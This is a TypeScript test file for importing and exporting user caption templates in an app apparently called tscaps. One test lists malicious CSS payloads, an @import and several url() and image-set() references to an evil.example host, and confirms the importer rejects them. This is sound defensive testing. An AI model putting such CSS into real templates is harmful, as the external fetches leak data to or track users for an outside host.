import { describe, expect, it } from 'vitest';
import { SvgFilterDefinitions, SvgFilterDefinitionsParser, TagConditionParser } from '@tscaps/engine';
import type { AlignmentConfig } from '@tscaps/engine';
import type { FileDownloader } from '@core/_shared/domain/FileDownloader';
import { BUILTIN_ASSETS } from '@core/assets/infrastructure/BuiltinAssets';
import { FontStackLibrary } from '@core/fonts/domain/FontStackLibrary';
import { StoredFontStackReader } from '@core/fonts/services/StoredFontStackReader';
import type { LineSplitterConfig } from '@core/line-splitter/domain/LineSplitterConfig';
import type { BehindActorTemplateConfig } from '@core/person-segmentation/domain/BehindActorTemplateConfig';
import { BehindActorTemplateConfigSerializer } from '@core/person-segmentation/services/BehindActorTemplateConfigSerializer';
import { ROTATION_DEFAULTS } from '@core/sheets/domain/RotationConfig';
import { TYPOGRAPHY_DEFAULTS } from '@core/sheets/domain/TypographyConfig';
import { TypographyConfigSerializer } from '@core/sheets/services/TypographyConfigSerializer';
import type { TelemetryEventProperties } from '@shared/telemetry';
import { ErrorNameTelemetryDescriber } from '@core/errors/services/ErrorNameTelemetryDescriber';
import type { Telemetry } from '@core/telemetry/domain/Telemetry';
import type { TelemetryEventName } from '@core/telemetry/domain/TelemetryEventName';
import { Template } from '@core/templates/domain/Template';
import type { FeaturesConfig } from '@core/templates/domain/definition/FeaturesConfig';
import type { RenderingConfig } from '@core/templates/domain/definition/RenderingConfig';
import type { TemplateMetadata } from '@core/templates/domain/TemplateMetadata';
import { CssAssetReferenceResolver } from '@core/templates/services/CssAssetReferenceResolver';
import { TemplateRecordMigrator } from '@core/templates/services/TemplateRecordMigrator';
import { TemplateSerializer } from '@core/templates/services/TemplateSerializer';
import { TemplateSoundReader } from '@core/templates/services/TemplateSoundReader';
import { UnrestrictedTemplateAccessPolicy } from '@core/templates/services/UnrestrictedTemplateAccessPolicy';
import { ExportUserTemplateAction } from '@core/user-templates/actions/ExportUserTemplateAction';
import { ImportUserTemplateAction } from '@core/user-templates/actions/ImportUserTemplateAction';
import { InvalidTemplateFileError } from '@core/user-templates/domain/InvalidTemplateFileError';
import { MAX_USER_TEMPLATES, type UserTemplate } from '@core/user-templates/domain/UserTemplate';
import { UserTemplateQuotaError } from '@core/user-templates/domain/UserTemplateQuotaError';
import type { UserTemplateRepository } from '@core/user-templates/domain/UserTemplateRepository';
import { ExternalTemplateCssValidator } from '@core/user-templates/services/ExternalTemplateCssValidator';
import { UserTemplateFileCodec } from '@core/user-templates/services/UserTemplateFileCodec';
import { UserTemplateNameValidator } from '@core/user-templates/services/UserTemplateNameValidator';
import { UserTemplatesStore } from '@core/user-templates/store/UserTemplatesStore';

class InMemoryUserTemplateRepository implements UserTemplateRepository {
  readonly saved: UserTemplate[] = [];

  async list(): Promise<readonly UserTemplate[]> {
    return [...this.saved];
  }

  async save(template: UserTemplate): Promise<void> {
    this.saved.push(template);
  }

  async delete(id: string): Promise<void> {
    const idx = this.saved.findIndex((item) => item.template.metadata.id === id);
    if (idx >= 0) this.saved.splice(idx, 1);
  }
}

class CapturingFileDownloader implements FileDownloader {
  lastBlob: Blob | null = null;
  lastFileName: string | null = null;

  download(blob: Blob, fileName: string): void {
    this.lastBlob = blob;
    this.lastFileName = fileName;
  }
}

class RecordingTelemetry implements Telemetry {
  readonly events: { name: TelemetryEventName; properties: TelemetryEventProperties }[] = [];

  capture(name: TelemetryEventName, properties: TelemetryEventProperties = {}): void {
    this.events.push({ name, properties });
  }
}

function makeSerializer(): TemplateSerializer {
  return new TemplateSerializer(
    new CssAssetReferenceResolver(BUILTIN_ASSETS),
    new SvgFilterDefinitionsParser(),
    new TemplateRecordMigrator(new StoredFontStackReader(new FontStackLibrary())),
    new BehindActorTemplateConfigSerializer(new TagConditionParser()),
    new TypographyConfigSerializer(),
    new TemplateSoundReader(),
  );
}

const ALIGNMENT: AlignmentConfig = {
  verticalAlign: 'bottom',
  verticalOffset: 0,
  horizontalAlign: 'center',
  horizontalOffset: 0,
};

const FEATURES = {
  anchor: { vertical: true },
  behindActorOverride: true,
  briefSceneMs: 0,
} as unknown as FeaturesConfig;

const RENDERING = {} as RenderingConfig;

const BEHIND_ACTOR: BehindActorTemplateConfig = {
  enabled: false,
  condition: null,
} as unknown as BehindActorTemplateConfig;

function makeUserTemplate(id: string, name: string, css = '.word { color: #ff0088; }'): UserTemplate {
  const now = new Date('2026-11-30T12:00:00Z');
  const template = new Template(
    { id, name, category: 'modern', unsupportedBrowsers: [] } as TemplateMetadata,
    TYPOGRAPHY_DEFAULTS,
    ROTATION_DEFAULTS,
    ALIGNMENT,
    RENDERING,
    FEATURES,
    BEHIND_ACTOR,
    [],
    [],
    { kind: 'none' } as unknown as LineSplitterConfig,
    [],
    [],
    SvgFilterDefinitions.empty(),
    css,
    '',
    [],
  );
  return {
    template,
    parentTemplateId: 'margo',
    createdAt: now,
    updatedAt: now,
  };
}

describe('ExportUserTemplateAction and ImportUserTemplateAction', () => {
  it('round-trips a saved template through a .tscaps-template file under a fresh id', async () => {
    const codec = new UserTemplateFileCodec(makeSerializer(), new ExternalTemplateCssValidator());
    const css = '.word { color: #ff0088; filter: url(#glow); mask-image: url("/app/assets/marker-stroke.png"); }';
    const original = makeUserTemplate('orig-id', 'My-Neon-Style', css);
    const store = new UserTemplatesStore([original]);
    const downloader = new CapturingFileDownloader();
    const telemetry = new RecordingTelemetry();

    const exporter = new ExportUserTemplateAction(
      store,
      codec,
      downloader,
      new UnrestrictedTemplateAccessPolicy(),
      telemetry,
      new ErrorNameTelemetryDescriber(),
    );
    exporter.execute('orig-id');

    expect(downloader.lastFileName).toBe('My-Neon-Style.tscaps-template');
    expect(downloader.lastBlob).not.toBeNull();

    const repo = new InMemoryUserTemplateRepository();
    const importStore = new UserTemplatesStore([]);
    const importer = new ImportUserTemplateAction(
      repo,
      codec,
      importStore,
      new UserTemplateNameValidator(),
      telemetry,
      new ErrorNameTelemetryDescriber(),
    );

    const file = new File([await downloader.lastBlob!.text()], downloader.lastFileName!, { type: 'application/json' });
    const imported = await importer.execute(file);

    expect(imported.template.metadata.id).not.toBe('orig-id');
    expect(imported.template.metadata.name).toBe('My-Neon-Style');
    expect(imported.template.getCss()).toBe(css);
    expect(imported.parentTemplateId).toBe('margo');
    expect(repo.saved).toHaveLength(1);
    expect(importStore.snapshot()).toHaveLength(1);
    expect(telemetry.events.map((event) => event.name)).toEqual(['template_exported', 'template_saved']);
    expect(telemetry.events[0]!.properties).toEqual({ from_template: true });
    expect(telemetry.events[1]!.properties).toMatchObject({ mode: 'import' });
  });

  it('rejects non-JSON, wrong kind, and unsupported envelope versions with InvalidTemplateFileError', async () => {
    const codec = new UserTemplateFileCodec(makeSerializer(), new ExternalTemplateCssValidator());
    const telemetry = new RecordingTelemetry();
    const importer = new ImportUserTemplateAction(
      new InMemoryUserTemplateRepository(),
      codec,
      new UserTemplatesStore([]),
      new UserTemplateNameValidator(),
      telemetry,
      new ErrorNameTelemetryDescriber(),
    );

    await expect(
      importer.execute(new File(['not-json{'], 'bad.tscaps-template')),
    ).rejects.toBeInstanceOf(InvalidTemplateFileError);

    await expect(
      importer.execute(new File([JSON.stringify({ kind: 'tscaps', exportVersion: 1, project: {} })], 'proj.tscaps')),
    ).rejects.toBeInstanceOf(InvalidTemplateFileError);

    await expect(
      importer.execute(new File([JSON.stringify({ kind: 'tscaps-template', exportVersion: 99, template: {} })], 'future.tscaps-template')),
    ).rejects.toBeInstanceOf(InvalidTemplateFileError);

    // Each refusal is reported by name only: the file's name never travels.
    expect(telemetry.events).toHaveLength(3);
    for (const event of telemetry.events) {
      expect(event.name).toBe('template_import_failed');
      expect(event.properties).toMatchObject({ mode: 'import', error_name: 'InvalidTemplateFileError' });
      expect(JSON.stringify(event.properties)).not.toMatch(/tscaps-template|proj\.tscaps/);
    }
  });

  it('rejects template files whose CSS uses @import or external URLs', async () => {
    const codec = new UserTemplateFileCodec(makeSerializer(), new ExternalTemplateCssValidator());
    const telemetry = new RecordingTelemetry();
    const importer = new ImportUserTemplateAction(
      new InMemoryUserTemplateRepository(),
      codec,
      new UserTemplatesStore([]),
      new UserTemplateNameValidator(),
      telemetry,
      new ErrorNameTelemetryDescriber(),
    );

    const attacks = [
      '@import url("https://evil.example/a.css"); .word { color: red; }',
      '.word { background: url("https://evil.example/leak.png"); }',
      '.word { background: url("//evil.example/leak.png"); }',
      '.word { background-image: image-set("https://evil.example/leak.png" 1x); }',
    ];

    for (const maliciousCss of attacks) {
      const encoded = codec.encode(makeUserTemplate('evil-id', 'Evil', maliciousCss));
      const file = new File([await encoded.blob.text()], encoded.fileName, { type: 'application/json' });
      await expect(importer.execute(file), maliciousCss).rejects.toBeInstanceOf(InvalidTemplateFileError);
    }
  });

  it('enforces MAX_USER_TEMPLATES before parsing on import', async () => {
    const codec = new UserTemplateFileCodec(makeSerializer(), new ExternalTemplateCssValidator());
    const full = Array.from({ length: MAX_USER_TEMPLATES }, (_, i) => makeUserTemplate(`id-${i}`, `T${i}`));
    const telemetry = new RecordingTelemetry();
    const importer = new ImportUserTemplateAction(
      new InMemoryUserTemplateRepository(),
      codec,
      new UserTemplatesStore(full),
      new UserTemplateNameValidator(),
      telemetry,
      new ErrorNameTelemetryDescriber(),
    );

    await expect(
      importer.execute(new File(['{}'], 'any.tscaps-template')),
    ).rejects.toBeInstanceOf(UserTemplateQuotaError);
  });
});
